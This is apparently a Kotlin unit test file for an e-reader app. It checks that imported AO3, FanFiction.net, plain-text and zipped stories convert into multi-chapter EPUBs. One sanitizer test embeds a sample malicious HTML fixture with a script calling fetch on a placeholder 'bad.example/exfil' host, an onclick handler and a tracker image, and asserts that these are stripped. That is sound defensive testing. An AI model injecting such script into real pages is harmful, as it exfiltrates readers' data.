package io.github.cidy02.kudos.works.converters

import io.github.cidy02.kudos.works.EpubImportMetadata
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Mirrors iOS `KudosTests/ImportedDocumentConverterTests.swift` (HTML, plain text and
 * archive cases) for READ-3. Every document here is invented.
 */
class ImportedDocumentChaptersTest {

    // MARK: AO3-shaped HTML download (iOS `ao3HTML`)

    private val ao3Html = """
        <!DOCTYPE html><html lang="en"><head><title>The Lantern Keeper - InventedWriter [Archive of Our Own]</title></head><body>
          <h1 class="title">The Lantern Keeper</h1>
          <h3 class="byline"><a rel="author" href="/users/InventedWriter">InventedWriter</a></h3>
          <div class="summary"><blockquote>A keeper waits for ships.</blockquote></div>
          <dl class="tags">
            <dt class="fandom">Fandom:</dt><dd class="fandom tags"><a class="tag">Invented Fandom</a></dd>
            <dt class="freeform">Additional Tags:</dt><dd class="freeform tags"><a class="tag">Quiet Evenings</a><a class="tag">quiet evenings</a></dd>
          </dl>
          <p>Source: https://archiveofourown.org/works/424242</p>
          <div id="chapters">
            <div class="chapter"><h2 class="heading">Chapter 1: Dusk</h2><p>The first lamp is lit.</p></div>
            <div class="chapter"><h2 class="heading">Chapter 2: Dawn</h2><p>The last lamp goes out.</p></div>
          </div>
        </body></html>
    """.trimIndent()

    @Test fun ao3HTMLDownloadSplitsIntoItsOwnChapters() {
        val result = HTMLWorkConverter().convertHtml(ao3Html, "file-name")!!
        assertEquals("The Lantern Keeper", result.metadata.title)
        assertEquals("InventedWriter", result.metadata.author)
        assertEquals("A keeper waits for ships.", result.metadata.summary)
        assertEquals(listOf("Chapter 1: Dusk", "Chapter 2: Dawn"), result.chapters.map { it.title })
        assertTrue(result.chapters[0].bodyHtml.contains("The first lamp is lit."))
        assertTrue(result.chapters[1].bodyHtml.contains("The last lamp goes out."))

        val epub = HTMLWorkConverter().convert("file-name", ao3Html.toByteArray())!!
        val entries = entries(epub)
        assertTrue(entries.containsKey("OEBPS/chapter-1.xhtml"))
        assertTrue(entries.containsKey("OEBPS/chapter-2.xhtml"))
        assertFalse(entries.containsKey("OEBPS/chapter-3.xhtml"))
        val nav = entries.getValue("OEBPS/nav.xhtml")
        assertTrue(nav.contains("""<a href="chapter-1.xhtml">Chapter 1: Dusk</a>"""))
        assertTrue(nav.contains("""<a href="chapter-2.xhtml">Chapter 2: Dawn</a>"""))
    }

    @Test fun ao3HTMLKeepsTheWorkURLSoAO3IdentitySurvivesConversion() {
        val epub = HTMLWorkConverter().convert("file-name", ao3Html.toByteArray())!!
        val metadata = EpubImportMetadata.inspect(epub)
        assertEquals("https://archiveofourown.org/works/424242", metadata.sourceUrl)
        assertEquals("The Lantern Keeper", metadata.title)
        assertEquals("InventedWriter", metadata.author)
    }

    @Test fun ao3TagsBecomeSubjectsOnceEach() {
        val result = HTMLWorkConverter().convertHtml(ao3Html, "file-name")!!
        assertEquals(listOf("Invented Fandom", "Quiet Evenings"), result.metadata.subjects)
        assertEquals(listOf("Invented Fandom", "Quiet Evenings"), EpubImportMetadata.inspect(
            HTMLWorkConverter().convert("file-name", ao3Html.toByteArray())!!
        ).subjects)
    }

    @Test fun languageComesFromTheHtmlElementAndDefaultsToEnglish() {
        val french = "<html lang=\"fr\"><body><p>Une phrase inventée.</p></body></html>"
        assertEquals("fr", HTMLWorkConverter().convertHtml(french, "f")!!.metadata.language)
        val unmarked = "<html><body><p>An invented sentence.</p></body></html>"
        assertEquals("en", HTMLWorkConverter().convertHtml(unmarked, "f")!!.metadata.language)
        val opf = entries(HTMLWorkConverter().convert("f", french.toByteArray())!!).getValue("OEBPS/content.opf")
        assertTrue(opf.contains("<dc:language>fr</dc:language>"))
    }

    @Test fun archiveSuffixIsStrippedFromABareTitleTag() {
        val html = "<html><head><title>Bare Title - Someone [Archive of Our Own]</title></head>" +
            "<body><p>Text.</p></body></html>"
        assertEquals("Bare Title - Someone", HTMLWorkConverter().convertHtml(html, "fallback")!!.metadata.title)
        val ffn = "<html><head><title>Paper Boats | FanFiction</title></head><body><p>Text.</p></body></html>"
        assertEquals("Paper Boats", HTMLWorkConverter().convertHtml(ffn, "fallback")!!.metadata.title)
    }

    @Test fun aPageWithNoTitleUsesTheFallback() {
        val html = "<html><body><p>Untitled prose.</p></body></html>"
        val result = HTMLWorkConverter().convertHtml(html, "my-file")!!
        assertEquals("my-file", result.metadata.title)
        assertEquals(listOf("my-file"), result.chapters.map { it.title })
    }

    @Test fun fanfictionNetSaveUsesItsStoryTextAndSelectedChapter() {
        val html = """
            <html><head><title>Paper Boats</title></head><body>
              <select id="chap_select"><option>1. Launch</option><option selected>2. Current</option></select>
              <div id="storytext"><p>Saved chapter body.</p></div>
            </body></html>
        """.trimIndent()
        val result = HTMLWorkConverter().convertHtml(html, "fallback")!!
        assertEquals(1, result.chapters.size)
        assertEquals("2. Current", result.chapters.single().title)
        assertTrue(result.chapters.single().bodyHtml.contains("Saved chapter body."))
        assertFalse(result.chapters.single().bodyHtml.contains("chap_select"))
    }

    @Test fun fanfictionNetSaveWithoutAPickerIsNamedAfterTheWork() {
        val html = "<html><head><title>Paper Boats</title></head><body><div id=\"storytext\"><p>Body.</p></div></body></html>"
        assertEquals("Paper Boats", HTMLWorkConverter().convertHtml(html, "fallback")!!.chapters.single().title)
    }

    @Test fun twoOrMoreHeadingsSplitALongPage() {
        val html = """
            <html><body>
              <h1>Morning</h1><p>Invented morning text.</p><p>More morning.</p>
              <h2>Evening</h2><p>Invented evening text.</p>
            </body></html>
        """.trimIndent()
        val result = HTMLWorkConverter().convertHtml(html, "fallback")!!
        assertEquals(listOf("Morning", "Evening"), result.chapters.map { it.title })
        assertTrue(result.chapters[0].bodyHtml.contains("More morning."))
        assertFalse(result.chapters[0].bodyHtml.contains("evening text"))
        assertTrue(result.chapters[1].bodyHtml.contains("Invented evening text."))
    }

    @Test fun oneHeadingIsJustATitleSoTheWholeBodyIsOneChapter() {
        val html = "<html><head><title>Single</title></head><body><h1>Single</h1><p>All of it.</p></body></html>"
        val result = HTMLWorkConverter().convertHtml(html, "fallback")!!
        assertEquals(listOf("Single"), result.chapters.map { it.title })
        assertTrue(result.chapters.single().bodyHtml.contains("All of it."))
    }

    @Test fun anEmptySingleAo3ChapterFallsThroughToTheWholeBody() {
        val html = """<html><body><div id="chapters"><div class="chapter"></div></div><p>Loose prose.</p></body></html>"""
        val result = HTMLWorkConverter().convertHtml(html, "fallback")!!
        assertEquals(listOf("fallback"), result.chapters.map { it.title })
        assertTrue(result.chapters.single().bodyHtml.contains("Loose prose."))
    }

    @Test fun ao3ChaptersWithoutHeadingsAreNumbered() {
        val html = """
            <html><body><div id="chapters">
              <div class="chapter"><p>One.</p></div><div class="chapter"><p>Two.</p></div>
            </div></body></html>
        """.trimIndent()
        assertEquals(listOf("Chapter 1", "Chapter 2"),
            HTMLWorkConverter().convertHtml(html, "fallback")!!.chapters.map { it.title })
    }

    @Test fun scriptsAndHandlersAndRemoteImagesAreStripped() {
        val html = """
            <html><body><div id="chapters"><div class="chapter"><h2>Ch 1</h2>
              <p onclick="steal()">Clickable prose.</p>
              <script>fetch('https://bad.example/exfil')</script>
              <iframe src="https://bad.example"></iframe>
              <img src="https://tracker.example/pixel.gif"/>
              <p style="color:red">Styled prose.</p>
            </div></div></body></html>
        """.trimIndent()
        val text = HTMLWorkConverter().convertHtml(html, "fallback")!!.chapters.single().bodyHtml
        assertTrue(text.contains("Clickable prose."))
        assertTrue(text.contains("Styled prose."))
        for (absent in listOf("script", "onclick", "iframe", "bad.example", "tracker.example", "<img", "color:red")) {
            assertFalse("$absent must be stripped: $text", text.contains(absent))
        }
    }

    @Test fun aPageWithNoProseIsRejectedRatherThanImportedBlank() {
        val html = "<html><body><script>renderApp()</script></body></html>"
        assertNull(HTMLWorkConverter().convertHtml(html, "fallback"))
        assertNull(HTMLWorkConverter().convert("fallback", html.toByteArray()))
    }

    @Test fun ao3NotesInAChapterBecomeAuthorNotes() {
        val html = """
            <html><body><div id="chapters">
              <div class="chapter"><h2 class="heading">One</h2><div class="notes"><p>Invented note.</p></div><p>Prose.</p></div>
              <div class="chapter"><h2 class="heading">Two</h2><p>More prose.</p></div>
            </div></body></html>
        """.trimIndent()
        val first = HTMLWorkConverter().convertHtml(html, "fallback")!!.chapters.first().bodyHtml
        assertTrue(first.contains("""class="author-note""""))
    }

    // MARK: Plain text

    @Test fun plainTextSplitsOnChapterHeadings() {
        val text = """
            Chapter 1: The Start

            First paragraph, line one
            and its continuation.

            Second paragraph.

            Chapter 2: The End

            Final paragraph.
        """.trimIndent()
        val result = PlainTextWorkConverter().convertText(text, "fallback")!!
        assertEquals(listOf("Chapter 1: The Start", "Chapter 2: The End"), result.chapters.map { it.title })
        // Hard-wrapped lines join into one paragraph; blank lines separate them.
        assertTrue(result.chapters[0].bodyHtml.contains("<p>First paragraph, line one and its continuation.</p>"))
        assertTrue(result.chapters[0].bodyHtml.contains("<p>Second paragraph.</p>"))
        assertEquals("fallback", result.metadata.title)
    }

    @Test fun proseMentioningAChapterNumberIsNotASplitPoint() {
        val text = """
            She read chapter 3 of the manual, then chapter 4, and sighed at what
            chapter 5 implied.

            Then she slept.
        """.trimIndent()
        assertEquals(1, PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.size)
    }

    @Test fun wordNumberedChaptersSplitToo() {
        val text = "Chapter One\n\nOpening.\n\nChapter Two - Rising\n\nMiddle.\n\nChapter Twenty\n\nLate."
        assertEquals(listOf("Chapter One", "Chapter Two - Rising", "Chapter Twenty"),
            PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun numbersPastTwentySpelledOutAreProse() {
        val text = "Chapter One\n\nOpening.\n\nChapter Thirty\n\nStill the first chapter."
        val result = PlainTextWorkConverter().convertText(text, "fallback")!!
        assertEquals(listOf("Chapter One"), result.chapters.map { it.title })
        assertTrue(result.chapters.single().bodyHtml.contains("Chapter Thirty"))
    }

    @Test fun romanNumeralsPartsAndShortFormsSplit() {
        val text = "Chapter IV\n\nA.\n\nPart 2: Away\n\nB.\n\nCh. 7\n\nC.\n\n12. Homecoming\n\nD."
        assertEquals(listOf("Chapter IV", "Part 2: Away", "Ch. 7", "12. Homecoming"),
            PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun aTrailingTitleNeedsASeparator() {
        // "chapter 5 implied." is prose that begins with the word, not a heading.
        val text = "Opening prose.\n\nchapter 5 implied.\n\nMore prose."
        assertEquals(1, PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.size)
        val titled = "Opening prose.\n\nChapter 5 - Implied\n\nMore prose."
        assertEquals(listOf("fallback", "Chapter 5 - Implied"),
            PlainTextWorkConverter().convertText(titled, "fallback")!!.chapters.map { it.title })
    }

    @Test fun aFormFeedBreaksLikeANewLine() {
        val text = "Chapter 1\nFirst.\u000CChapter 2\nSecond."
        assertEquals(listOf("Chapter 1", "Chapter 2"),
            PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun windowsAndOldMacLineEndingsSplitToo() {
        val text = "Chapter 1\r\nFirst.\r\n\r\nChapter 2\rSecond."
        assertEquals(listOf("Chapter 1", "Chapter 2"),
            PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun proseBeforeTheFirstHeadingTakesTheWorkTitleAndUntitledBreaksAreNumbered() {
        val text = "A foreword.\n\nChapter 1\n\nBody.\n\n* * *\n\nAfter the break.\n\n## Afterword\n\nThanks."
        assertEquals(listOf("fallback", "Chapter 1", "Chapter 3", "Afterword"),
            PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun aHeadingWithNothingAfterItMakesNoChapter() {
        val text = "Chapter 1\n\nBody.\n\nChapter 2\n\n"
        assertEquals(listOf("Chapter 1"), PlainTextWorkConverter().convertText(text, "fallback")!!.chapters.map { it.title })
    }

    @Test fun plainTextEscapesMarkupCharacters() {
        val body = PlainTextWorkConverter().convertText("5 < 6 & \"quoted\" <not a tag>", "f")!!.chapters.single().bodyHtml
        assertTrue(body.contains("&lt;") && body.contains("&amp;"))
        assertFalse(body.contains("<not a tag>"))
    }

    @Test fun emptyFileIsRejected() {
        assertNull(PlainTextWorkConverter().convertText("   \n\n  ", "f"))
        assertNull(PlainTextWorkConverter().convert("f", "   \n\n  ".toByteArray()))
    }

    @Test fun plainTextConversionBuildsAMultiChapterEpub() {
        val epub = PlainTextWorkConverter().convert("Stars", "Chapter 1\n\nA.\n\nChapter 2\n\nB.".toByteArray())!!
        val metadata = EpubImportMetadata.inspect(epub)
        assertEquals("Stars", metadata.title)
        assertEquals(2, metadata.localChapterCount)
        assertEquals(2, metadata.wordCount)
    }

    // MARK: Archives

    @Test fun zipOfChapterFilesBecomesOneWorkInNaturalOrder() {
        val zip = zip(
            "story/part10.txt" to "Tenth part.",
            "story/part2.html" to "<html><body><p>Second part.</p></body></html>",
            "__MACOSX/story/._part2.html" to "junk",
            "story/.hidden.txt" to "hidden"
        )
        val epub = ArchiveWorkConverter.convert("Bundle", zip)!!
        val entries = entries(epub)
        assertTrue(entries.getValue("OEBPS/chapter-1.xhtml").contains("Second part."))
        assertTrue(entries.getValue("OEBPS/chapter-2.xhtml").contains("Tenth part."))
        assertFalse(entries.containsKey("OEBPS/chapter-3.xhtml"))
        val nav = entries.getValue("OEBPS/nav.xhtml")
        assertTrue(nav.indexOf(">part2<") in 0 until nav.indexOf(">part10<"))
        assertTrue(entries.getValue("OEBPS/content.opf").contains("<dc:title>Bundle</dc:title>"))
    }

    @Test fun aMemberKeepsItsOwnChapterSplitsAndTheFirstKnownAuthorWins() {
        val zip = zip(
            "1.html" to """<html><body><h3 class="byline"><a rel="author">First Writer</a></h3><p>One.</p></body></html>""",
            "2.txt" to "Chapter 1\n\nTwo.\n\nChapter 2\n\nThree.",
            "3.html" to """<html><body><h3 class="byline"><a rel="author">Second Writer</a></h3><p>Four.</p></body></html>"""
        )
        val epub = ArchiveWorkConverter.convert("Bundle", zip)!!
        val metadata = EpubImportMetadata.inspect(epub)
        assertEquals("First Writer", metadata.author)
        assertEquals(4, metadata.localChapterCount)
    }

    @Test fun zipWithNothingReadableFails() {
        assertNull(ArchiveWorkConverter.convert("Bundle", zip("notes.bin" to "x", "empty.txt" to "  ")))
    }

    private fun zip(vararg members: Pair<String, String>): ByteArray {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zos ->
            for ((name, body) in members) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(body.toByteArray())
                zos.closeEntry()
            }
        }
        return out.toByteArray()
    }

    private fun entries(epub: ByteArray): Map<String, String> =
        ZipInputStream(ByteArrayInputStream(epub)).use { zip ->
            generateSequence { zip.nextEntry }.associate { it.name to zip.readBytes().toString(Charsets.UTF_8) }
        }.also { assertNotNull(it["mimetype"]) }
}
